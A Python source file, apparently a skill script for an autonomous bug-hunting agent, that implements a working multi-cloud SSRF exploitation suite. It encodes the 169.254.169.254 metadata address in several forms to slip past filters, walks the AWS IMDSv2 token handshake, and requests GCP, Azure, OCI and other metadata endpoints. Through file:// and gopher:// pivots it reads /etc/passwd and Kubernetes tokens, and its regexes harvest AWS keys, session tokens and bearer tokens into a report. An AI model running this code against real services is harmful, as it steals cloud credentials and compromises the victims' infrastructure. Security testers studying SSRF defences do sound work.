#!/usr/bin/env python3
"""
skills/web-hunter/scripts/cloud_ssrf_pivot.py
Industrial-grade Autonomous Multi-Cloud SSRF Exploitation & Filter Bypass Suite.
Targets: AWS (IMDSv1 & IMDSv2), GCP, Azure, Kubernetes, and internal RFC1918 services.

Hardened against Trap 3:
  Vector A (URL-Only / GET-only): Tailored for webhooks, avatar fetchers, PDF exporters.
  Vector B (Header-Capable / CRLF / Proxy): Full IMDSv2 handshake, GCP Metadata-Flavor, Azure headers.
  Vector C (Blind SSRF / OOB): Canary token generation for asynchronous callback correlation.
"""

import argparse
import json
import os
import re
import socket
import ssl
import struct
import sys
import time
import urllib.parse
from typing import Dict, List, Optional, Tuple
import urllib.request
import urllib.error

_COMMON_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..", "_common"))
if _COMMON_DIR not in sys.path:
    sys.path.insert(0, _COMMON_DIR)
from artex_guard import (
    allow_internal_targets as _guard_allow_internal,
    check_ssrf_url as _guard_url,
    guarded_urlopen as _guarded_urlopen,
    enforce_program_profile as _enforce_program_profile,
    insecure_tls_enabled as _insecure_tls_enabled,
    scale_timeout as _scale_timeout,
    truncate_text as _truncate_text,
)

# Regex patterns for harvested credentials and sensitive proof
REGEX_AWS_KEY_ID = re.compile(r'\b(A(?:KI|SI)A[0-9A-Z]{16})\b')
REGEX_AWS_SECRET_KEY = re.compile(r'["\']?(?:SecretAccessKey|secret_access_key)["\']?\s*[:=]\s*["\']?([a-zA-Z0-9/+=]{40})["\']?')
REGEX_AWS_SESSION_TOKEN = re.compile(r'["\']?(?:Token|SessionToken)["\']?\s*[:=]\s*["\']?([a-zA-Z0-9/+=]{100,})["\']?')
REGEX_GCP_TOKEN = re.compile(r'\b(ya29\.[0-9A-Za-z\-_]{50,})\b')
REGEX_JWT_TOKEN = re.compile(r'\b(eyJ[a-zA-Z0-9_\-]{10,}\.eyJ[a-zA-Z0-9_\-]{10,}\.[a-zA-Z0-9_\-]+)\b')
REGEX_PASSWD_FILE = re.compile(r'root:.*?:0:0:')
REGEX_WIN_INI = re.compile(r'\[(?:extensions|fonts|mci extensions)\]', re.IGNORECASE)


class IPEncoder:
    """Generates representations of IPv4 addresses to bypass filter regexes."""

    @staticmethod
    def to_decimal(ip_str: str) -> str:
        """Convert '169.254.169.254' to 2852039166."""
        packed = socket.inet_aton(ip_str)
        return str(struct.unpack("!I", packed)[0])

    @staticmethod
    def to_hex(ip_str: str) -> str:
        """Convert '169.254.169.254' to '0xa9fea9fe'."""
        packed = socket.inet_aton(ip_str)
        val = struct.unpack("!I", packed)[0]
        return hex(val)

    @staticmethod
    def to_dotted_hex(ip_str: str) -> str:
        """Convert '169.254.169.254' to '0xa9.0xfe.0xa9.0xfe'."""
        octets = [hex(int(x)) for x in ip_str.split(".")]
        return ".".join(octets)

    @staticmethod
    def to_octal(ip_str: str) -> str:
        """Convert '169.254.169.254' to '0251.0372.0251.0372'."""
        octets = [f"0{int(x):o}" for x in ip_str.split(".")]
        return ".".join(octets)

    @staticmethod
    def to_ipv6_mapped(ip_str: str) -> str:
        """Convert '169.254.169.254' to '[::ffff:169.254.169.254]'."""
        return f"[::ffff:{ip_str}]"

    @staticmethod
    def to_dns_rebind(ip_str: str) -> str:
        """Return nip.io wildcard DNS name resolving to target IP."""
        return f"{ip_str}.nip.io"

    @classmethod
    def generate_all_bypasses(cls, ip_str: str) -> List[Dict[str, str]]:
        """Return list of encoded representations with descriptions."""
        bypasses = [
            {"type": "standard", "repr": ip_str},
            {"type": "decimal", "repr": cls.to_decimal(ip_str)},
            {"type": "hex", "repr": cls.to_hex(ip_str)},
            {"type": "dotted_hex", "repr": cls.to_dotted_hex(ip_str)},
            {"type": "octal", "repr": cls.to_octal(ip_str)},
            {"type": "ipv6_mapped", "repr": cls.to_ipv6_mapped(ip_str)},
            {"type": "dns_rebind_nip", "repr": cls.to_dns_rebind(ip_str)},
            {"type": "url_encoded", "repr": urllib.parse.quote(ip_str)},
            {"type": "double_url_encoded", "repr": urllib.parse.quote(urllib.parse.quote(ip_str))},
            {"type": "overflow_octal", "repr": f"0000000{int(ip_str.split('.')[0]):o}.0{int(ip_str.split('.')[1]):o}.0{int(ip_str.split('.')[2]):o}.0{int(ip_str.split('.')[3]):o}"}
        ]
        return bypasses


class CloudSSRFSuite:
    def __init__(self, target_endpoint: str, param_name: str = "url", method: str = "GET",
                 oob_domain: Optional[str] = None, timeout: int = 5,
                 proxy: str = "", allow_private_lab: Optional[bool] = None,
                 strict_dns: Optional[bool] = None, insecure: Optional[bool] = None):
        self.target_endpoint = target_endpoint
        self.param_name = param_name
        self.method = method.upper()
        self.oob_domain = oob_domain
        self.timeout = _scale_timeout(timeout)
        self.proxy = (proxy or os.environ.get("HTTPS_PROXY") or os.environ.get("HTTP_PROXY") or "").strip()
        self.allow_private_lab = _guard_allow_internal() if allow_private_lab is None else bool(allow_private_lab)
        self.strict_dns = (os.environ.get("ARTEX_STRICT_DNS") == "1") if strict_dns is None else bool(strict_dns)
        self.insecure = _insecure_tls_enabled() if insecure is None else bool(insecure)
        self.results = []

    def _ssl_context(self):
        if not self.insecure:
            return None
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        return ctx

    def build_test_url(self, payload: str) -> str:
        """Inject payload into target endpoint."""
        parsed = urllib.parse.urlparse(self.target_endpoint)
        query_dict = urllib.parse.parse_qs(parsed.query)
        query_dict[self.param_name] = [payload]
        new_query = urllib.parse.urlencode(query_dict, doseq=True)
        return urllib.parse.urlunparse((
            parsed.scheme,
            parsed.netloc,
            parsed.path,
            parsed.params,
            new_query,
            parsed.fragment
        ))

    def dispatch_probe(self, payload_url: str, extra_headers: Optional[Dict[str, str]] = None, http_method: str = "") -> Tuple[int, str, Dict]:
        """Dispatch HTTP request to target endpoint carrying SSRF payload."""
        headers = {
            "User-Agent": os.environ.get("ARTEX_OPSEC_USER_AGENT") or "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
            "Accept": "*/*"
        }
        if extra_headers:
            headers.update(extra_headers)

        eff_method = (http_method or self.method or "GET").upper()
        if self.strict_dns:
            os.environ["ARTEX_STRICT_DNS"] = "1"
        _enforce_program_profile(
            self.target_endpoint,
            method=eff_method,
            allow_internal=self.allow_private_lab,
            skip_dns=bool(self.proxy),
        )
        _guard_url(
            self.target_endpoint,
            allow_internal=self.allow_private_lab,
            skip_dns=bool(self.proxy),
        )
        ssl_ctx = self._ssl_context()

        if eff_method == "GET":
            req_url = self.build_test_url(payload_url)
            req = urllib.request.Request(req_url, headers=headers, method="GET")
            try:
                with _guarded_urlopen(
                    req,
                    timeout=self.timeout,
                    context=ssl_ctx,
                    method="GET",
                    allow_internal=self.allow_private_lab,
                    skip_dns=bool(self.proxy),
                    proxy=self.proxy,
                ) as resp:
                    status = resp.status
                    body = resp.read().decode("utf-8", errors="replace")
                    resp_headers = dict(resp.headers)
                    return status, body, resp_headers
            except urllib.error.HTTPError as e:
                body = e.read().decode("utf-8", errors="replace")
                return e.code, body, dict(e.headers)
            except Exception as e:
                return 0, str(e), {}
        else:
            # PUT / POST / PATCH request (supports IMDSv2 token PUT handshake when Vector B permits method override)
            data = urllib.parse.urlencode({self.param_name: payload_url}).encode("utf-8")
            headers["Content-Type"] = "application/x-www-form-urlencoded"
            req = urllib.request.Request(self.target_endpoint, data=data, headers=headers, method=eff_method)
            try:
                with _guarded_urlopen(
                    req,
                    timeout=self.timeout,
                    context=ssl_ctx,
                    method=eff_method,
                    allow_internal=self.allow_private_lab,
                    skip_dns=bool(self.proxy),
                    proxy=self.proxy,
                ) as resp:
                    status = resp.status
                    body = resp.read().decode("utf-8", errors="replace")
                    return status, body, dict(resp.headers)
            except urllib.error.HTTPError as e:
                body = e.read().decode("utf-8", errors="replace")
                return e.code, body, dict(e.headers)
            except Exception as e:
                return 0, str(e), {}

    def extract_proof(self, body: str) -> Dict[str, str]:
        """Harvest leaked credentials and proof artifacts."""
        proof = {}

        # AWS
        aws_keys = REGEX_AWS_KEY_ID.findall(body)
        if aws_keys:
            proof["aws_access_key_id"] = aws_keys[0]
        aws_secrets = REGEX_AWS_SECRET_KEY.findall(body)
        if aws_secrets:
            proof["aws_secret_access_key"] = aws_secrets[0]
        aws_tokens = REGEX_AWS_SESSION_TOKEN.findall(body)
        if aws_tokens:
            proof["aws_session_token"] = aws_tokens[0]

        # GCP
        gcp_tokens = REGEX_GCP_TOKEN.findall(body)
        if gcp_tokens:
            proof["gcp_oauth_token"] = gcp_tokens[0]

        # Azure / JWT
        jwt_tokens = REGEX_JWT_TOKEN.findall(body)
        if jwt_tokens and not aws_tokens and not gcp_tokens:
            proof["azure_bearer_token"] = jwt_tokens[0]

        # Local File Inclusion
        if REGEX_PASSWD_FILE.search(body):
            proof["lfi_evidence"] = "root:x:0:0: passwd entry discovered"
        if REGEX_WIN_INI.search(body):
            proof["lfi_evidence"] = "[extensions] win.ini entry discovered"

        # Kubernetes ServiceAccount token via LFI
        if "var/run/secrets/kubernetes.io/serviceaccount" in body or (body.strip().startswith("eyJ") and body.strip().count(".") == 2):
            tok = body.strip()
            if tok.startswith("eyJ") and tok.count(".") == 2:
                proof["k8s_sa_token"] = tok

        return proof

    def run_vector_a_url_only(self) -> List[Dict]:
        """
        Vector A: URL-only GET SSRF.
        Targets IMDSv1, GCP, Azure, Kubernetes, LFI, and internal services without requiring custom headers.
        """
        findings = []
        imds_bypasses = IPEncoder.generate_all_bypasses("169.254.169.254")

        # 1. AWS IMDSv1 Probes
        for bp in imds_bypasses:
            test_url = f"http://{bp['repr']}/latest/meta-data/iam/security-credentials/"
            status, body, _ = self.dispatch_probe(test_url)
            if status == 200 and body.strip() and not body.lstrip().startswith("<"):
                # Potential AWS role name listed
                role_name = body.strip().splitlines()[0]
                cred_url = f"http://{bp['repr']}/latest/meta-data/iam/security-credentials/{role_name}"
                c_status, c_body, _ = self.dispatch_probe(cred_url)
                proof = self.extract_proof(c_body)
                findings.append({
                    "vector": "VECTOR_A_URL_ONLY",
                    "cloud_provider": "AWS_EC2_IMDSv1",
                    "bypass_type": bp["type"],
                    "probe_url": cred_url,
                    "status_code": c_status,
                    "extracted_role": role_name,
                    "proof": proof,
                    "raw_excerpt": c_body[:500]
                })
                break  # Confirmed AWS IMDSv1, no need to spam all bypasses

        # 2. GCP Metadata (computeMetadata/v1/project/project-id)
        for gcp_host in ["metadata.google.internal", "169.254.169.254"]:
            gcp_url = f"http://{gcp_host}/computeMetadata/v1/project/project-id"
            status, body, _ = self.dispatch_probe(gcp_url)
            if status == 200 and body:
                findings.append({
                    "vector": "VECTOR_A_URL_ONLY",
                    "cloud_provider": "GCP_COMPUTE",
                    "bypass_type": "standard",
                    "probe_url": gcp_url,
                    "status_code": status,
                    "proof": {"project_id": body.strip()},
                    "raw_excerpt": body[:500]
                })

        # 3. Azure App Service / VM OAuth
        for bp in imds_bypasses[:3]:
            azure_url = f"http://{bp['repr']}/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
            status, body, _ = self.dispatch_probe(azure_url)
            proof = self.extract_proof(body)
            if proof.get("azure_bearer_token"):
                findings.append({
                    "vector": "VECTOR_A_URL_ONLY",
                    "cloud_provider": "AZURE_IMDS",
                    "bypass_type": bp["type"],
                    "probe_url": azure_url,
                    "status_code": status,
                    "proof": proof,
                    "raw_excerpt": body[:500]
                })

        # 4. AWS ECS Task Metadata, Alibaba Cloud, Tencent Cloud & DigitalOcean IMDS probes
        for extra_provider, extra_url in (
            ("AWS_ECS_METADATA", "http://169.254.170.2/v2/credentials/"),
            ("ALIBABA_CLOUD_IMDS", "http://100.100.100.200/latest/meta-data/ram/security-credentials/"),
            ("TENCENT_CLOUD_IMDS", "http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/"),
            ("DIGITALOCEAN_IMDS", "http://169.254.169.254/metadata/v1.json"),
        ):
            status, body, _ = self.dispatch_probe(extra_url)
            if status == 200 and body.strip() and not body.lstrip().startswith("<"):
                proof = self.extract_proof(body)
                if proof or any(k in body.lower() for k in ("accesskeyid", "droplet_id", "security-credentials", "token")):
                    findings.append({
                        "vector": "VECTOR_A_URL_ONLY",
                        "cloud_provider": extra_provider,
                        "bypass_type": "standard",
                        "probe_url": extra_url,
                        "status_code": status,
                        "proof": proof or {"raw_metadata": _truncate_text(body.strip(), 300)},
                        "raw_excerpt": _truncate_text(body, 500),
                    })

        # 5. Local File Inclusion (LFI / K8s SA Token / Alternate Schemes)
        lfi_payloads = [
            "file:///var/run/secrets/kubernetes.io/serviceaccount/token",
            "file:///etc/passwd",
            "file:///c:/windows/win.ini",
            "gopher://127.0.0.1:6379/_INFO",
            "dict://127.0.0.1:11211/stats"
        ]
        for lfi in lfi_payloads:
            status, body, _ = self.dispatch_probe(lfi)
            proof = self.extract_proof(body)
            if proof:
                findings.append({
                    "vector": "VECTOR_A_SCHEME_PIVOT",
                    "cloud_provider": "INTERNAL_OR_LOCAL",
                    "bypass_type": "uri_scheme",
                    "probe_url": lfi,
                    "status_code": status,
                    "proof": proof,
                    "raw_excerpt": body[:500]
                })

        # 4. Oracle Cloud Infrastructure (OCI) IMDSv2 with Authorization: Bearer Oracle
        oci_url = "http://169.254.169.254/opc/v2/instance/"
        status, body, _ = self.dispatch_probe(oci_url, extra_headers={"Authorization": "Bearer Oracle"})
        if status == 200 and body and ("ocid1." in body or "compartmentId" in body):
            findings.append({
                "vector": "VECTOR_B_HEADER_INJECTED",
                "cloud_provider": "ORACLE_CLOUD_IMDSv2",
                "bypass_type": "bearer_oracle_header",
                "probe_url": oci_url,
                "status_code": status,
                "proof": self.extract_proof(body) or {"instance_metadata": _truncate_text(body, 300)},
                "raw_excerpt": _truncate_text(body, 500),
            })

        return findings

    def run_vector_b_header_capable(self) -> List[Dict]:
        """
        Vector B: Header-capable / proxy / CRLF injection SSRF.
        Executes full AWS IMDSv2 token acquisition, GCP Metadata-Flavor header, Azure Metadata header.
        """
        findings = []

        # 1. AWS IMDSv2 Handshake (retry both sink's configured HTTP method and PUT override):
        # Step 1: PUT /latest/api/token with X-aws-ec2-metadata-token-ttl-seconds: 21600
        token_endpoint = "http://169.254.169.254/latest/api/token"
        put_headers = {"X-aws-ec2-metadata-token-ttl-seconds": "21600"}
        status, token_body, _ = self.dispatch_probe(token_endpoint, extra_headers=put_headers, http_method=self.method)
        if not (status == 200 and token_body and len(token_body.strip()) > 10 and not token_body.lstrip().startswith("<")):
            status, token_body, _ = self.dispatch_probe(token_endpoint, extra_headers=put_headers, http_method="PUT")

        if status == 200 and token_body and len(token_body.strip()) > 10:
            session_token = token_body.strip()
            # Step 2: GET /latest/meta-data/iam/security-credentials/ with X-aws-ec2-metadata-token
            get_headers = {"X-aws-ec2-metadata-token": session_token}
            cred_list_url = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
            c_status, c_body, _ = self.dispatch_probe(cred_list_url, extra_headers=get_headers, http_method="GET")
            if c_status == 200 and c_body.strip():
                role = c_body.strip().splitlines()[0]
                cred_url = f"http://169.254.169.254/latest/meta-data/iam/security-credentials/{role}"
                f_status, f_body, _ = self.dispatch_probe(cred_url, extra_headers=get_headers, http_method="GET")
                proof = self.extract_proof(f_body)
                findings.append({
                    "vector": "VECTOR_B_IMDSv2_HANDSHAKE",
                    "cloud_provider": "AWS_EC2_IMDSv2",
                    "bypass_type": "session_token_exchange",
                    "probe_url": cred_url,
                    "status_code": f_status,
                    "session_token": session_token,
                    "extracted_role": role,
                    "proof": proof,
                    "raw_excerpt": f_body[:500]
                })

        # 2. GCP Compute Engine with Metadata-Flavor: Google
        gcp_url = "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
        gcp_headers = {"Metadata-Flavor": "Google"}
        status, body, _ = self.dispatch_probe(gcp_url, extra_headers=gcp_headers)
        if status == 200 and body:
            proof = self.extract_proof(body)
            findings.append({
                "vector": "VECTOR_B_HEADER_INJECTED",
                "cloud_provider": "GCP_COMPUTE",
                "bypass_type": "metadata_flavor_header",
                "probe_url": gcp_url,
                "status_code": status,
                "proof": proof,
                "raw_excerpt": body[:500]
            })

        # 3. Azure VM with Metadata: true
        azure_url = "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
        azure_headers = {"Metadata": "true"}
        status, body, _ = self.dispatch_probe(azure_url, extra_headers=azure_headers)
        if status == 200 and body:
            proof = self.extract_proof(body)
            findings.append({
                "vector": "VECTOR_B_HEADER_INJECTED",
                "cloud_provider": "AZURE_IMDS",
                "bypass_type": "metadata_true_header",
                "probe_url": azure_url,
                "status_code": status,
                "proof": proof,
                "raw_excerpt": body[:500]
            })

        # 4. Oracle Cloud Infrastructure (OCI) IMDSv2 with Authorization: Bearer Oracle
        oci_url = "http://169.254.169.254/opc/v2/instance/"
        status, body, _ = self.dispatch_probe(oci_url, extra_headers={"Authorization": "Bearer Oracle"})
        if status == 200 and body and ("ocid1." in body or "compartmentId" in body):
            findings.append({
                "vector": "VECTOR_B_HEADER_INJECTED",
                "cloud_provider": "ORACLE_CLOUD_IMDSv2",
                "bypass_type": "bearer_oracle_header",
                "probe_url": oci_url,
                "status_code": status,
                "proof": self.extract_proof(body) or {"instance_metadata": _truncate_text(body, 300)},
                "raw_excerpt": _truncate_text(body, 500),
            })

        return findings

    def run_vector_c_blind_oob(self) -> Dict:
        """
        Vector C: Blind SSRF with Out-of-Band (OOB) canaries.
        Emits probe tokens and instructions to poll OOB interaction listeners.
        """
        if not self.oob_domain:
            self.oob_domain = f"ssrf-{int(time.time())}.oob.artex.internal"

        canary_id = f"canary-{int(time.time() * 1000) % 1000000}"
        oob_probe_url = f"http://{canary_id}.{self.oob_domain}/probe"
        status, _, _ = self.dispatch_probe(oob_probe_url)

        return {
            "vector": "VECTOR_C_BLIND_OOB",
            "canary_id": canary_id,
            "oob_probe_url": oob_probe_url,
            "dispatched_status": status,
            "verification_instruction": f"Poll OOB listener for DNS or HTTP hit matching '{canary_id}'."
        }

    def execute_all(self) -> Dict:
        """Run all vectors and return consolidated report."""
        vec_a = self.run_vector_a_url_only()
        vec_b = self.run_vector_b_header_capable()
        vec_c = self.run_vector_c_blind_oob()

        all_findings = vec_a + vec_b
        return {
            "target": self.target_endpoint,
            "param": self.param_name,
            "method": self.method,
            "timestamp": time.time(),
            "total_exploitable_findings": len(all_findings),
            "findings": all_findings,
            "blind_oob_canary": vec_c
        }


def main():
    parser = argparse.ArgumentParser(description="Autonomous Multi-Cloud SSRF Exploitation & Filter Bypass Suite")
    parser.add_argument("--url", required=True, help="Target URL with vulnerable sink or parameter")
    parser.add_argument("--param", default="url", help="Parameter name to inject (default: 'url')")
    parser.add_argument("--method", default="GET", choices=["GET", "POST", "PUT", "PATCH", "DELETE"], help="HTTP method (default: GET)")
    parser.add_argument("--oob-domain", help="Custom OOB canary domain for blind SSRF")
    parser.add_argument("--proxy", default="", help="Optional upstream HTTP proxy URL")
    parser.add_argument("--allow-private-lab", action="store_true", help="Permit RFC1918/loopback targets when authorized")
    parser.add_argument("--strict-dns", action="store_true", help="Fail closed when DNS resolution fails")
    parser.add_argument("--insecure", action="store_true", help="Allow self-signed/invalid TLS certificates")
    parser.add_argument("--output", default="cloud_ssrf_report.json", help="Path to write JSON findings")

    args = parser.parse_args()
    if args.allow_private_lab:
        os.environ["ARTEX_ALLOW_INTERNAL_TARGETS"] = "1"
    if args.strict_dns:
        os.environ["ARTEX_STRICT_DNS"] = "1"
    if args.insecure:
        os.environ["ARTEX_INSECURE_TLS"] = "1"
    suite = CloudSSRFSuite(
        target_endpoint=args.url,
        param_name=args.param,
        method=args.method,
        oob_domain=args.oob_domain,
        proxy=args.proxy,
        allow_private_lab=True if args.allow_private_lab else None,
        strict_dns=True if args.strict_dns else None,
        insecure=True if args.insecure else None,
    )

    results = suite.execute_all()
    out_dir = os.path.dirname(os.path.abspath(args.output))
    if out_dir:
        os.makedirs(out_dir, exist_ok=True)
    with open(args.output, "w", encoding="utf-8") as f:
        json.dump(results, f, indent=2)

    print(json.dumps({
        "status": "success",
        "output_file": args.output,
        "total_findings": results["total_exploitable_findings"],
        "blind_oob_canary": results["blind_oob_canary"]["oob_probe_url"]
    }))


if __name__ == "__main__":
    main()
